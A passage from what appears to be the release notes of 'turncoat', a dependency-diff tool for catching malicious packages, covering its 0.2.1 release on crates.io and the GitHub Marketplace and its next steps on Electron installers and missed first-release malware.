  reports `turncoat 0.2.1` and gives the same five fixture results as 0.2.0. `turncoat-core`
  and `turncoat` 0.2.1 published to crates.io from the tagged commit.
- Listed on the GitHub Marketplace by the owner from the v0.2.1 release:
  [turncoat dependency diff](https://github.com/marketplace/actions/turncoat-dependency-diff).

## Next

- Electron, continued: plain NSIS installers.
- First-release malware: 148 misses left (8.2%); most show nothing at any severity (no
  network, process or `exec` call at all: partial samples), the rest are call-time code that
  isn't a strong signal.
